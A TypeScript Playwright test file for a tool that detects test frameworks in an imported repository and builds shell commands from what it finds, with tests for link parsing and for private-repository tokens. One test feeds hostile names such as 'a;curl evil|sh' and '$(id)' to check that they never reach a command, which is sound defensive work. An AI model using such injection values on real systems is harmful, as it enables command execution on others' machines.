/**
 * Bringing in an existing test project from its link: what people paste, what
 * is worked out from the files, and the API that does it (roles, private
 * repositories, nothing kept). The shell commands that come out are built from
 * names in the repository, so hostile names are tested too.
 */
import { test, expect } from '@playwright/test';
import { spawn, spawnSync } from 'node:child_process';
import { mkdirSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { gzipSync } from 'node:zlib';
import { startServer } from '../src/server/index.js';
import { packTar } from '../src/scripts/archive.js';
import { detectProject, type DetectOptions } from '../src/scripts/detect.js';
import { parseRepoLink } from '../src/scripts/inspect.js';
import { TMP } from './helpers.js';

const detect = (files: Record<string, string>, o: Partial<DetectOptions> = {}) =>
  detectProject({ paths: Object.keys(files), read: (p) => files[p] }, { executor: 'docker', platform: 'linux', grid: true, name: 'shop', canUseDir: true, ...o });
const dep = (...ids: string[]) => ids.map((i) => `<dependency><artifactId>${i}</artifactId></dependency>`).join('');
const json = (o: unknown) => JSON.stringify(o);

test.describe('links people paste', () => {
  for (const [given, url, tail] of [
    ['https://github.com/acme/shop', 'https://github.com/acme/shop', []],
    ['  github.com/acme/shop  ', 'https://github.com/acme/shop', []],
    ['git@github.com:acme/shop.git', 'https://github.com/acme/shop.git', []],
    ['git clone https://github.com/acme/shop.git', 'https://github.com/acme/shop.git', []],
    ['https://github.com/acme/shop/tree/main/e2e/web?tab=readme#top', 'https://github.com/acme/shop', ['main', 'e2e', 'web']],
    ['https://github.com/acme/shop/blob/main/pom.xml', 'https://github.com/acme/shop', ['main']],
    ['https://github.com/acme/shop/pulls', 'https://github.com/acme/shop', []],
    ['https://gitlab.com/group/sub/shop/-/tree/main/e2e', 'https://gitlab.com/group/sub/shop', ['main', 'e2e']],
    ['https://bitbucket.org/acme/shop/src/main/', 'https://bitbucket.org/acme/shop', ['main']],
  ] as Array<[string, string, string[]]>) test(given.trim(), () => { expect(parseRepoLink(given)).toEqual({ url, tail }); });

  test('not a link, or a token in the link', () => {
    expect(() => parseRepoLink('my tests')).toThrow(/repository link/);
    expect(() => parseRepoLink('https://me:ghp_x@github.com/a/b')).toThrow(/token field/);
  });
});

test.describe('what is worked out from the files', () => {
  test('Maven: Selenium and Cucumber, with the API tests in a profile as a suite of their own', () => {
    const pom = `<project><!-- <artifactId>karate</artifactId> --><properties><testng.version>7</testng.version><maven.compiler.source>11</maven.compiler.source></properties>${dep('selenium-java', 'cucumber-java', 'junit')}<profiles>
      <profile><id>remote</id><properties><execution>remote</execution></properties></profile>
      <profile><id>parallel</id><build><artifactId>maven-surefire-plugin</artifactId><groups>x</groups></build></profile>
      <profile><id>api</id>${dep('testng', 'rest-assured')}<artifactId>maven-surefire-plugin</artifactId><suiteXmlFile>testng.xml</suiteXmlFile></profile></profiles></project>`;
    const d = detect({ 'pom.xml': pom, 'src/test/java/D.java': 'System.getenv("SELENIUM_REMOTE_URL"); System.getenv("SHOP_PASSWORD"); System.getenv("BASE_URL")', '.env.example': 'BASE_URL=https://staging.example.com\nSHOP_PASSWORD=changeme\n' });
    expect(d.suites.map((s) => [s.name, s.framework, s.command, s.useGrid, s.notes])).toEqual([
      ['shop: UI tests', 'Selenium, Cucumber', 'mvn -B test', true, []],
      ['shop: API tests', 'REST Assured, TestNG', 'mvn -B test -Papi', false, []],
    ]);
    expect(d.suites[0]).toMatchObject({ runtime: 'java-maven', results: ['**/target/surefire-reports/TEST-*.xml'] });
    expect(d.variables).toEqual([
      { name: 'SHOP_PASSWORD', secret: true, file: 'src/test/java/D.java' },
      { name: 'BASE_URL', secret: false, file: 'src/test/java/D.java', example: 'https://staging.example.com' },
    ]);
  });

  test('Selenium that reads another name for the grid gets it; one that reads none gets a note', () => {
    const files = (code: string) => ({ 'pom.xml': `<project>${dep('selenium-java', 'testng')}</project>`, 'src/test/java/D.java': code });
    expect(detect(files('System.getenv("HUB_URL")')).suites[0].command).toBe('export HUB_URL="$SELENIUM_REMOTE_URL"; mvn -B test');
    expect(detect(files('new ChromeDriver()')).suites[0].notes[0]).toContain('SELENIUM_REMOTE_URL');
    expect(detect(files('System.getenv("SELENIUM_REMOTE_URL")'), { grid: false }).suites[0].useGrid).toBe(false);
  });

  test('Maven modules are one suite; the wrapper, failsafe and a newer Java are used', () => {
    const d = detect({ 'pom.xml': '<project><modules/><maven.compiler.release>25</maven.compiler.release></project>', 'web/pom.xml': `<project>${dep('selenide', 'maven-failsafe-plugin')}</project>`, 'web/src/test/java/A.java': '', mvnw: '', '.mvn/wrapper/maven-wrapper.properties': '' });
    expect(d.suites).toHaveLength(1);
    expect(d.suites[0]).toMatchObject({ command: 'sh ./mvnw -B verify', image: 'maven:3.9-eclipse-temurin-25', results: ['**/target/surefire-reports/TEST-*.xml', '**/target/failsafe-reports/TEST-*.xml'] });
  });

  test('Gradle, .NET and a shell script', () => {
    expect(detect({ 'build.gradle.kts': 'testImplementation("org.testng:testng")', 'src/test/kotlin/A.kt': '' }).suites[0]).toMatchObject({ runtime: 'java-gradle', framework: 'TestNG', command: 'gradle test --no-daemon' });
    expect(detect({ 'Shop.sln': '', 'T/T.csproj': '<TargetFramework>net9.0</TargetFramework> Microsoft.NET.Test.Sdk NUnit' }).suites[0]).toMatchObject({ runtime: 'dotnet', image: 'mcr.microsoft.com/dotnet/sdk:9.0', command: 'dotnet test "Shop.sln" --logger trx --results-directory results' });
    expect(detect({ 'run-tests.sh': '' }).suites[0]).toMatchObject({ runtime: 'shell', command: 'sh ./run-tests.sh' });
  });

  test('Playwright: the image of the locked version, and the project\'s own script when it only runs the tests', () => {
    const files = { 'package.json': json({ scripts: { test: 'playwright test --project=chromium' }, devDependencies: { '@playwright/test': '^1.60.0' } }), 'package-lock.json': json({ packages: { 'node_modules/@playwright/test': { version: '1.61.0' } } }), 'playwright.config.ts': '' };
    expect(detect(files).suites[0]).toMatchObject({ image: 'mcr.microsoft.com/playwright:v1.61.0-noble', setup: 'npm ci', command: 'npm run test -- --reporter=list,junit', env: { PLAYWRIGHT_JUNIT_OUTPUT_NAME: 'results/junit.xml' }, useGrid: false });
    expect(detect(files, { executor: 'local' }).suites[0].setup).toBe('npm ci && npx playwright install');
    expect(detect({ ...files, 'package.json': json({ scripts: { test: 'npm run lint && playwright test' }, devDependencies: { '@playwright/test': '^1.60.0' } }) }).suites[0].command).toBe('npx playwright test --reporter=list,junit');
  });

  test('Cypress, Jest, Vitest, Mocha with Selenium, WebdriverIO, and an unknown tool behind npm test', () => {
    const pkg = (deps: string[], scripts = {}) => ({ 'package.json': json({ scripts, devDependencies: Object.fromEntries(deps.map((d) => [d, '1.0.0'])) }) });
    const first = (deps: string[], more = {}, scripts = {}) => detect({ ...pkg(deps, scripts), ...more }).suites[0];
    expect(first(['cypress'])).toMatchObject({ runtime: 'cypress', setup: 'npm install' });
    expect(first(['jest'])).toMatchObject({ setup: 'npm install && npm install --no-save jest-junit', results: ['junit.xml'] });
    expect(first(['vitest']).command).toContain('--outputFile.junit=results/junit.xml');
    expect(first(['mocha', 'selenium-webdriver'])).toMatchObject({ framework: 'Selenium, Mocha', useGrid: true, notes: [] });
    expect(first(['@wdio/cli', '@wdio/junit-reporter'], { 'wdio.bs.conf.js': '', 'wdio.conf.js': "outputDir: './out', junit SELENIUM_REMOTE_URL" })).toMatchObject({ command: 'npx wdio run wdio.conf.js', results: ['out/**/*.xml'], notes: [] });
    expect(first([], {}, { test: 'ava' })).toMatchObject({ command: 'npm test' });
    expect(detect(pkg([], { test: 'echo "Error: no test specified" && exit 1' })).suites).toEqual([]);
  });

  test('Python: pytest, Robot Framework and Behave, in a folder of its own on the studio machine', () => {
    expect(detect({ 'requirements.txt': 'selenium\npytest', 'tests/test_a.py': 'os.environ["SELENIUM_REMOTE_URL"]' }).suites[0]).toMatchObject({ setup: 'python -m pip install -r requirements.txt', command: 'python -m pytest --junitxml=results/junit.xml', useGrid: true, notes: [] });
    expect(detect({ 'requirements.txt': 'requests', 'tests/test_a.py': '' }, { executor: 'local' }).suites[0]).toMatchObject({ name: 'shop: API tests', setup: 'python3 -m venv .hwvenv && .hwvenv/bin/python -m pip install -r requirements.txt pytest', command: '.hwvenv/bin/python -m pytest --junitxml=results/junit.xml' });
    expect(detect({ 'requirements.txt': 'robotframework', 'suites/a.robot': '' }).suites[0].command).toBe('python -m robot --outputdir results --xunit junit.xml suites');
    expect(detect({ 'requirements.txt': 'behave' }).suites[0].command).toContain('-m behave --junit');
  });

  test('a project in a folder: git suites start there, uploads change into it', () => {
    const files = { 'README.md': '', 'e2e/requirements.txt': 'pytest', 'e2e/test_a.py': '' };
    expect(detect(files).suites[0]).toMatchObject({ dir: 'e2e', command: 'python -m pytest --junitxml=results/junit.xml', results: ['results/junit.xml'] });
    const up = detect(files, { canUseDir: false }).suites[0];
    expect(up).toMatchObject({ setup: 'cd e2e && python -m pip install -r requirements.txt', command: 'cd e2e && python -m pytest --junitxml=results/junit.xml', results: ['e2e/results/junit.xml'] });
    expect(up.dir).toBeUndefined();
  });

  test('names a shell would act on never reach a command', () => {
    const evil = 'a;curl evil|sh';
    const d = detect({
      [`${evil}/pom.xml`]: dep('selenium-java'), [`${evil}/src/test/A.java`]: '', '$(id)/package.json': json({ devDependencies: { jest: '1' } }),
      'requirements.txt': 'robotframework', '`id`/x.robot': '', 'requirements-test;id.txt': '',
      'pom.xml': `${dep('selenium-java')}<profile><id>api;id</id><groups>x</groups></profile>`,
    }, { canUseDir: false });
    expect(d.suites.length).toBeGreaterThan(0);
    for (const s of d.suites) expect(`${s.setup}\n${s.command}\n${s.image ?? ''}`).not.toMatch(/evil|\bid\b|`|\$\(/);
  });
});

test('API: a private repository asks for a token, the token is used but not kept, and only owners may look', async () => {
  const root = path.join(TMP, 'inspect-remote');
  rmSync(root, { recursive: true, force: true });
  const src = path.join(root, 'src');
  mkdirSync(path.join(src, 'qa'), { recursive: true });
  writeFileSync(path.join(src, 'qa/requirements.txt'), 'pytest\n');
  writeFileSync(path.join(src, 'qa/test_shop.py'), '');
  const g = (args: string[], cwd: string) => { const r = spawnSync('git', args, { cwd, env: { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@e', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@e' } }); expect(r.status, r.stderr.toString()).toBe(0); };
  g(['init', '-q', '-b', 'team/main'], src); g(['add', '.'], src); g(['commit', '-qm', 'x'], src);
  g(['clone', '-q', '--bare', src, path.join(root, 'shop.git')], root);
  const git = createServer((req, res) => {
    if (req.headers.authorization !== `Basic ${Buffer.from('x-access-token:ghp_good').toString('base64')}`) { res.writeHead(401, { 'www-authenticate': 'Basic realm="git"' }); res.end(); return; }
    const u = new URL(req.url!, 'http://x');
    const cgi = spawn('git', ['http-backend'], { env: { ...process.env, GIT_PROJECT_ROOT: root, GIT_HTTP_EXPORT_ALL: '1', PATH_INFO: u.pathname, QUERY_STRING: u.search.slice(1), REQUEST_METHOD: req.method!, CONTENT_TYPE: String(req.headers['content-type'] ?? ''), HTTP_CONTENT_ENCODING: String(req.headers['content-encoding'] ?? ''), REMOTE_ADDR: '127.0.0.1' } });
    req.pipe(cgi.stdin);
    const chunks: Buffer[] = [];
    cgi.stdout.on('data', (c) => chunks.push(c));
    cgi.on('close', () => {
      const all = Buffer.concat(chunks); const cut = all.indexOf('\r\n\r\n');
      let status = 200;
      for (const l of all.subarray(0, cut).toString().split('\r\n')) { const [k, v] = l.split(/:\s*/, 2); if (k === 'Status') status = Number(v.slice(0, 3)); else res.setHeader(k, v); }
      res.statusCode = status; res.end(all.subarray(cut + 4));
    });
  });
  await new Promise<void>((r) => git.listen(0, '127.0.0.1', r));
  const host = `127.0.0.1:${(git.address() as { port: number }).port}`;
  const dataDir = path.join(TMP, 'data-inspect');
  rmSync(dataDir, { recursive: true, force: true });
  const server = await startServer({ port: 0, dataDir, ai: null, rateLimit: false, grid: false, auth: 'local', scripts: { executor: 'local', tickMs: 0, gitAllowedHosts: [host] } });
  const base = `http://localhost:${server.port}`;
  const call = async (method: string, p: string, body?: unknown, cookie = '', raw = false) => {
    const r = await fetch(base + p, { method, headers: { 'content-type': raw ? 'application/octet-stream' : 'application/json', cookie }, body: raw ? new Uint8Array(body as Buffer) : body ? json(body) : undefined });
    return { status: r.status, json: await r.json().catch(() => ({})) as any, cookie: r.headers.getSetCookie().map((c) => c.split(';')[0]).join('; ') };
  };
  const left = () => readdirSync(tmpdir()).filter((f) => f.startsWith('healwright-inspect-')).length;
  try {
    const before = left();
    expect((await call('POST', '/api/workspaces/default/suite-inspect', { url: 'https://github.com/a/b' })).status).toBe(401);
    const me = await call('POST', '/api/auth/setup', { name: 'Ana', email: 'ana@example.com', password: 'correct horse battery' });
    const ask = (b: unknown) => call('POST', '/api/workspaces/default/suite-inspect', b, me.cookie);
    expect((await ask({ url: `http://${host}/shop.git` })).json).toEqual({ needsToken: true, tokenRefused: false });
    expect((await ask({ url: `http://${host}/shop.git`, token: 'ghp_bad' })).json).toEqual({ needsToken: true, tokenRefused: true });
    const ok = await ask({ url: `http://${host}/shop.git`, token: 'ghp_good' });
    expect(ok.json.suites[0]).toMatchObject({ name: 'shop/qa: Tests', runtime: 'python', dir: 'qa' });
    expect(json(ok.json)).not.toContain('ghp_good');
    expect((await ask({ url: 'https://127.0.0.1/a/b' })).json.error).toMatch(/private network/);
    const up = await call('POST', '/api/workspaces/default/suite-inspect/files?name=shop.tgz', gzipSync(packTar([{ path: 'shop/pytest.ini', data: '' }, { path: 'shop/test_a.py', data: '' }])), me.cookie, true);
    expect(up.json).toMatchObject({ source: { kind: 'upload', files: 2 }, suites: [{ name: 'shop: Tests' }] });
    expect(left()).toBe(before);
    expect((await call('GET', '/api/workspaces/default/suites', undefined, me.cookie)).json).toEqual([]);
  } finally { await server.close(); await new Promise((r) => git.close(r)); }
});
